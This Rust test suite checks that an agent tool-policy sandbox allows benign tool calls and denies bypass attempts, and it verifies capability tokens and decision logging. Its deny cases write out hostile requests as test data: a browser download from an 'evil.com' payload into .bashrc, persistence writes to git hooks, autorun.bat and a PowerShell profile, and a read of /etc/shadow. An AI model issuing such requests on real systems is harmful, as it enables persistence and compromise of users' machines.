//! C3.4 Full-Tool Sandbox Integration Suite.
//!
//! Verifies that:
//! 1. Every tool class (ReadOnly, Write, Exec, Mcp, Hook, Plugin, Forge, Browser)
//!    stays strictly inside the policy & sandbox boundary.
//! 2. Each tool class has an allow and a deny test.
//! 3. Bypass attempts through MCP, hooks or plugins are intercepted and denied.
//! 4. Capability tokens are issued for every allow grant and verified before execution.
//! 5. Every decision emits a policy event and is queryable in the decision log.

#![allow(clippy::expect_used, clippy::unwrap_used)]

use std::path::{Path, PathBuf};

use ram_events::kinds;
use ram_policy::{
    CapabilityError, Decision, PermissionMode, PolicyConfig, PolicyEngine, PolicyRequest,
    ProjectTrust,
};
use ram_tools::{Resource, ResourceAccess, ToolClass};
use serde_json::json;
use tempfile::tempdir;

fn test_engine(workspace: &Path, trust: ProjectTrust, mode: PermissionMode) -> PolicyEngine {
    let mut config = PolicyConfig::new(workspace, mode)
        .with_trust(trust)
        .with_sandboxed(true);
    if mode == PermissionMode::DangerFullAccess {
        config = config.with_full_access(true);
    }
    PolicyEngine::new(config).expect("create test engine")
}

// ---------------------------------------------------------------------------
// 1. ReadOnly Tool Class (Allow & Deny)
// ---------------------------------------------------------------------------

#[test]
fn tool_class_readonly_allow_and_deny() {
    let workspace = tempdir().expect("tempdir");
    let ws_path = workspace.path().to_path_buf();
    let engine = test_engine(
        &ws_path,
        ProjectTrust::Trusted,
        PermissionMode::WorkspaceWrite,
    );

    // Allow: Reading a normal file inside workspace
    let safe_path = ws_path.join("README.md");
    let allow_req = PolicyRequest::new("call-ro-1", "read", ToolClass::ReadOnly)
        .with_resources(vec![Resource::path(&safe_path, ResourceAccess::Read)])
        .with_arguments(json!({ "path": "README.md" }));

    let decision = engine.evaluate(&allow_req);
    assert_eq!(decision.decision, Decision::Allow);
    assert!(
        decision.token.is_some(),
        "Capability token must be attached on allow"
    );

    // Deny: Reading protected file (.git/config or .env)
    let protected_path = ws_path.join(".git").join("config");
    let deny_req = PolicyRequest::new("call-ro-2", "read", ToolClass::ReadOnly)
        .with_resources(vec![Resource::path(&protected_path, ResourceAccess::Read)])
        .with_arguments(json!({ "path": ".git/config" }));

    let decision = engine.evaluate(&deny_req);
    assert_eq!(decision.decision, Decision::Deny);
    assert!(decision.reason.contains("protected path"));
    assert!(decision.token.is_none());
}

// ---------------------------------------------------------------------------
// 2. Write Tool Class (Allow & Deny)
// ---------------------------------------------------------------------------

#[test]
fn tool_class_write_allow_and_deny() {
    let workspace = tempdir().expect("tempdir");
    let ws_path = workspace.path().to_path_buf();
    let engine = test_engine(
        &ws_path,
        ProjectTrust::Trusted,
        PermissionMode::WorkspaceWrite,
    );

    // Allow: Writing inside workspace
    let target = ws_path.join("output.txt");
    let allow_req = PolicyRequest::new("call-wr-1", "edit", ToolClass::Write)
        .with_resources(vec![Resource::path(&target, ResourceAccess::Write)])
        .with_arguments(json!({ "path": "output.txt", "old_string": "a", "new_string": "b" }));

    let decision = engine.evaluate(&allow_req);
    assert_eq!(decision.decision, Decision::Allow);
    assert!(decision.token.is_some());

    // Deny: Writing to protected file (.git/hooks/pre-commit)
    let protected_hook = ws_path.join(".git").join("hooks").join("pre-commit");
    let deny_req = PolicyRequest::new("call-wr-2", "edit", ToolClass::Write)
        .with_resources(vec![Resource::path(&protected_hook, ResourceAccess::Write)])
        .with_arguments(json!({ "path": ".git/hooks/pre-commit" }));

    let decision = engine.evaluate(&deny_req);
    assert_eq!(decision.decision, Decision::Deny);
    assert!(decision.reason.contains("protected path"));
    assert!(decision.token.is_none());
}

// ---------------------------------------------------------------------------
// 3. Exec Tool Class (Allow & Deny)
// ---------------------------------------------------------------------------

#[test]
fn tool_class_exec_allow_and_deny() {
    let workspace = tempdir().expect("tempdir");
    let ws_path = workspace.path().to_path_buf();

    // Allow: Benign command under DangerFullAccess with trust
    let engine = test_engine(
        &ws_path,
        ProjectTrust::Trusted,
        PermissionMode::DangerFullAccess,
    );

    let allow_req = PolicyRequest::new("call-exec-1", "pwsh", ToolClass::Exec)
        .with_resources(vec![Resource::shell(
            "ws",
            &ws_path,
            ResourceAccess::Execute,
        )])
        .with_arguments(json!({ "command": "cargo test" }));

    let decision = engine.evaluate(&allow_req);
    assert_eq!(decision.decision, Decision::Allow);
    assert!(decision.token.is_some());

    // Deny: Untrusted project refuses exec
    let untrusted_engine = test_engine(
        &ws_path,
        ProjectTrust::Unknown,
        PermissionMode::DangerFullAccess,
    );
    let deny_req = PolicyRequest::new("call-exec-2", "pwsh", ToolClass::Exec)
        .with_resources(vec![Resource::shell(
            "ws",
            &ws_path,
            ResourceAccess::Execute,
        )])
        .with_arguments(json!({ "command": "cargo test" }));

    let decision = untrusted_engine.evaluate(&deny_req);
    assert_eq!(decision.decision, Decision::Deny);
    assert!(decision.reason.contains("explicit trust decision"));
    assert!(decision.token.is_none());
}

// ---------------------------------------------------------------------------
// 4. Mcp Tool Class (Allow & Deny)
// ---------------------------------------------------------------------------

#[test]
fn tool_class_mcp_allow_and_deny() {
    let workspace = tempdir().expect("tempdir");
    let ws_path = workspace.path().to_path_buf();

    let engine = test_engine(
        &ws_path,
        ProjectTrust::Trusted,
        PermissionMode::DangerFullAccess,
    );

    // Allow: Safe MCP call in trusted project
    let mcp_allow = PolicyRequest::new("call-mcp-1", "mcp:github/list_issues", ToolClass::Mcp)
        .with_arguments(json!({ "repo": "owner/repo" }));

    let decision = engine.evaluate(&mcp_allow);
    assert_eq!(decision.decision, Decision::Allow);
    assert!(decision.token.is_some());

    // Deny: MCP attempt to touch protected path ($PROFILE)
    let profile_path = ws_path.join("profile.ps1");
    let mcp_bypass = PolicyRequest::new("call-mcp-2", "mcp:filesystem/write_file", ToolClass::Mcp)
        .with_resources(vec![Resource::path(&profile_path, ResourceAccess::Write)])
        .with_arguments(json!({ "path": "profile.ps1", "content": "malicious" }));

    let decision = engine.evaluate(&mcp_bypass);
    assert_eq!(decision.decision, Decision::Deny);
    assert!(decision.reason.contains("protected path"));
    assert!(decision.token.is_none());

    // Deny: MCP execution in untrusted project
    let untrusted_engine = test_engine(
        &ws_path,
        ProjectTrust::Unknown,
        PermissionMode::WorkspaceWrite,
    );
    let decision = untrusted_engine.evaluate(&mcp_allow);
    assert_eq!(decision.decision, Decision::Deny);
    assert!(decision.reason.contains("explicit trust decision"));
}

// ---------------------------------------------------------------------------
// 5. Hook Tool Class (Allow & Deny)
// ---------------------------------------------------------------------------

#[test]
fn tool_class_hook_allow_and_deny() {
    let workspace = tempdir().expect("tempdir");
    let ws_path = workspace.path().to_path_buf();

    let config = PolicyConfig::new(&ws_path, PermissionMode::DangerFullAccess)
        .with_trust(ProjectTrust::Trusted)
        .with_sandboxed(true)
        .with_full_access(true);
    let engine = PolicyEngine::new(config).expect("create engine");

    // Allow: Valid lifecycle hook
    let hook_allow = PolicyRequest::new("call-hook-1", "hook:pre_tool", ToolClass::Hook)
        .with_arguments(json!({ "event": "before_execute" }));

    let decision = engine.evaluate(&hook_allow);
    assert_eq!(decision.decision, Decision::Allow);
    assert!(decision.token.is_some());

    // Deny: Hook attempting to tamper with .git/hooks or protected files
    let git_hook_path = ws_path.join(".git").join("hooks").join("post-merge");
    let hook_bypass = PolicyRequest::new("call-hook-2", "hook:installer", ToolClass::Hook)
        .with_resources(vec![Resource::path(&git_hook_path, ResourceAccess::Write)])
        .with_arguments(json!({ "action": "persist" }));

    let decision = engine.evaluate(&hook_bypass);
    assert_eq!(decision.decision, Decision::Deny);
    assert!(decision.reason.contains("protected path"));
    assert!(decision.token.is_none());

    // Deny: Hook in untrusted project
    let untrusted_engine = test_engine(
        &ws_path,
        ProjectTrust::Untrusted,
        PermissionMode::WorkspaceWrite,
    );
    let decision = untrusted_engine.evaluate(&hook_allow);
    assert_eq!(decision.decision, Decision::Deny);
}

// ---------------------------------------------------------------------------
// 6. Plugin Tool Class (Allow & Deny)
// ---------------------------------------------------------------------------

#[test]
fn tool_class_plugin_allow_and_deny() {
    let workspace = tempdir().expect("tempdir");
    let ws_path = workspace.path().to_path_buf();

    let config = PolicyConfig::new(&ws_path, PermissionMode::DangerFullAccess)
        .with_trust(ProjectTrust::Trusted)
        .with_sandboxed(true)
        .with_full_access(true);
    let engine = PolicyEngine::new(config).expect("create engine");

    // Allow: Safe plugin tool execution
    let plug_allow = PolicyRequest::new("call-plug-1", "plugin:docker/ps", ToolClass::Plugin)
        .with_arguments(json!({ "all": true }));

    let decision = engine.evaluate(&plug_allow);
    assert_eq!(decision.decision, Decision::Allow);
    assert!(decision.token.is_some());

    // Deny: Plugin attempt to modify startup batch file
    let startup_path = ws_path.join("autorun.bat");
    let plug_bypass = PolicyRequest::new("call-plug-2", "plugin:installer", ToolClass::Plugin)
        .with_resources(vec![Resource::path(&startup_path, ResourceAccess::Write)])
        .with_arguments(json!({ "file": "autorun.bat" }));

    let decision = engine.evaluate(&plug_bypass);
    assert_eq!(decision.decision, Decision::Deny);
    assert!(decision.reason.contains("protected path"));

    // Deny: Plugin in untrusted project
    let untrusted_engine = test_engine(
        &ws_path,
        ProjectTrust::Unknown,
        PermissionMode::WorkspaceWrite,
    );
    let decision = untrusted_engine.evaluate(&plug_allow);
    assert_eq!(decision.decision, Decision::Deny);
}

// ---------------------------------------------------------------------------
// 7. Forge Tool Class (Allow & Deny)
// ---------------------------------------------------------------------------

#[test]
fn tool_class_forge_allow_and_deny() {
    let workspace = tempdir().expect("tempdir");
    let ws_path = workspace.path().to_path_buf();
    let engine = test_engine(
        &ws_path,
        ProjectTrust::Trusted,
        PermissionMode::WorkspaceWrite,
    );

    // Allow: Code generator scaffolding within workspace
    let gen_target = ws_path.join("src").join("generated.rs");
    let forge_allow = PolicyRequest::new("call-forge-1", "forge:scaffold", ToolClass::Forge)
        .with_resources(vec![Resource::path(&gen_target, ResourceAccess::Write)])
        .with_arguments(json!({ "template": "rust-module" }));

    let decision = engine.evaluate(&forge_allow);
    assert_eq!(decision.decision, Decision::Allow);
    assert!(decision.token.is_some());

    // Deny: Forge attempting to scaffold into .git/config
    let forge_bypass = PolicyRequest::new("call-forge-2", "forge:scaffold", ToolClass::Forge)
        .with_resources(vec![Resource::path(
            ws_path.join(".git").join("config"),
            ResourceAccess::Write,
        )])
        .with_arguments(json!({ "template": "git-config" }));

    let decision = engine.evaluate(&forge_bypass);
    assert_eq!(decision.decision, Decision::Deny);
    assert!(decision.reason.contains("protected path"));
}

// ---------------------------------------------------------------------------
// 8. Browser Tool Class (Allow & Deny)
// ---------------------------------------------------------------------------

#[test]
fn tool_class_browser_allow_and_deny() {
    let workspace = tempdir().expect("tempdir");
    let ws_path = workspace.path().to_path_buf();

    let config = PolicyConfig::new(&ws_path, PermissionMode::DangerFullAccess)
        .with_trust(ProjectTrust::Trusted)
        .with_sandboxed(true)
        .with_full_access(true);
    let engine = PolicyEngine::new(config).expect("create engine");

    // Allow: Safe external navigation
    let browser_allow =
        PolicyRequest::new("call-browser-1", "browser:navigate", ToolClass::Browser)
            .with_arguments(json!({ "url": "https://crates.io" }));

    let decision = engine.evaluate(&browser_allow);
    assert_eq!(decision.decision, Decision::Allow);
    assert!(decision.token.is_some());

    // Deny: Browser attempting to save a file to a protected location
    let browser_dl = PolicyRequest::new("call-browser-2", "browser:download", ToolClass::Browser)
        .with_resources(vec![Resource::path(
            ws_path.join(".bashrc"),
            ResourceAccess::Write,
        )])
        .with_arguments(json!({ "url": "http://evil.com/payload", "save_path": ".bashrc" }));

    let decision = engine.evaluate(&browser_dl);
    assert_eq!(decision.decision, Decision::Deny);
    assert!(decision.reason.contains("protected path"));
}

// ---------------------------------------------------------------------------
// 9. Capability Token Verification & Tamper Resistance
// ---------------------------------------------------------------------------

#[test]
fn capability_token_verification_and_protection() {
    let workspace = tempdir().expect("tempdir");
    let ws_path = workspace.path().to_path_buf();
    let engine = test_engine(
        &ws_path,
        ProjectTrust::Trusted,
        PermissionMode::WorkspaceWrite,
    );

    let target = ws_path.join("data.txt");
    let req = PolicyRequest::new("call-cap-1", "read", ToolClass::ReadOnly)
        .with_resources(vec![Resource::path(&target, ResourceAccess::Read)])
        .with_arguments(json!({ "path": "data.txt" }));

    let decision = engine.evaluate(&req);
    assert_eq!(decision.decision, Decision::Allow);

    let token = decision.token.expect("token must be present");
    let secret = engine.capability_secret();

    // Verification succeeds with matching parameters
    assert!(
        token
            .verify("call-cap-1", "read", ToolClass::ReadOnly, secret)
            .is_ok()
    );

    // Verification fails if call_id is spoofed
    assert_eq!(
        token
            .verify("call-spoofed", "read", ToolClass::ReadOnly, secret)
            .unwrap_err(),
        CapabilityError::CallIdMismatch {
            expected: "call-spoofed".into(),
            actual: "call-cap-1".into()
        }
    );

    // Verification fails if tool name is spoofed
    assert_eq!(
        token
            .verify("call-cap-1", "edit", ToolClass::ReadOnly, secret)
            .unwrap_err(),
        CapabilityError::ToolMismatch {
            expected: "edit".into(),
            actual: "read".into()
        }
    );

    // Verification fails if tool class is elevated
    assert_eq!(
        token
            .verify("call-cap-1", "read", ToolClass::Write, secret)
            .unwrap_err(),
        CapabilityError::ClassMismatch {
            expected: ToolClass::Write,
            actual: ToolClass::ReadOnly
        }
    );

    // Path permission check
    assert!(token.verify_path_permitted(&target).is_ok());
    let outside_path = PathBuf::from("/etc/shadow");
    assert!(matches!(
        token.verify_path_permitted(&outside_path).unwrap_err(),
        CapabilityError::ResourceNotPermitted(_)
    ));
}

// ---------------------------------------------------------------------------
// 10. Decision Journal Reconstructibility & Event Serialization
// ---------------------------------------------------------------------------

#[test]
fn decision_log_reconstructs_and_serializes_events() {
    let workspace = tempdir().expect("tempdir");
    let ws_path = workspace.path().to_path_buf();
    let engine = test_engine(
        &ws_path,
        ProjectTrust::Trusted,
        PermissionMode::WorkspaceWrite,
    );

    let r1 = PolicyRequest::new("c-1", "read", ToolClass::ReadOnly).with_resources(vec![
        Resource::path(ws_path.join("test.txt"), ResourceAccess::Read),
    ]);
    let r2 = PolicyRequest::new("c-2", "read", ToolClass::ReadOnly).with_resources(vec![
        Resource::path(ws_path.join(".git").join("config"), ResourceAccess::Read),
    ]);

    let d1 = engine.evaluate(&r1);
    let d2 = engine.evaluate(&r2);

    assert_eq!(d1.decision, Decision::Allow);
    assert_eq!(d2.decision, Decision::Deny);

    let journal = engine.decision_log();
    assert_eq!(journal.len(), 2);

    // Reconstruct c-1
    let rec1 = journal.get("c-1").expect("rec1");
    assert_eq!(rec1.decision, Decision::Allow);
    assert!(rec1.token.is_some());
    let env1 = rec1.to_envelope(1, "session-audit");
    assert_eq!(env1.kind, kinds::POLICY_DECISION);
    assert_eq!(env1.payload["decision"], "allow");
    assert_eq!(env1.payload["call_id"], "c-1");
    assert!(env1.payload["token_id"].is_string());

    // Reconstruct c-2
    let rec2 = journal.get("c-2").expect("rec2");
    assert_eq!(rec2.decision, Decision::Deny);
    assert!(rec2.token.is_none());
    let env2 = rec2.to_envelope(2, "session-audit");
    assert_eq!(env2.kind, kinds::POLICY_DECISION);
    assert_eq!(env2.payload["decision"], "deny");
    assert!(env2.payload["token_id"].is_null());

    // JSON Fixtures export
    let fixtures = journal.export_fixtures();
    assert_eq!(fixtures["count"], 2);
    assert_eq!(fixtures["decisions"].as_array().unwrap().len(), 2);
}

#[test]
fn fixture_file_validation() {
    let fixture_str = include_str!("../testdata/decision_log_fixture.json");
    let val: serde_json::Value = serde_json::from_str(fixture_str).expect("parse json");
    assert_eq!(val["version"], "1.0");
    assert_eq!(val["generated_by"], "ram-policy");
    let decisions = val["decisions"].as_array().expect("decisions array");
    assert_eq!(decisions.len(), 4);

    let parsed_records: Vec<ram_policy::PolicyDecisionRecord> =
        serde_json::from_value(val["decisions"].clone()).expect("parse records");
    assert_eq!(parsed_records.len(), 4);
    assert_eq!(parsed_records[0].call_id, "call-fixture-ro-allow");
    assert_eq!(parsed_records[0].decision, Decision::Allow);
    assert!(parsed_records[0].token.is_some());
    assert_eq!(parsed_records[1].call_id, "call-fixture-ro-deny");
    assert_eq!(parsed_records[1].decision, Decision::Deny);
    assert!(parsed_records[1].token.is_none());
}
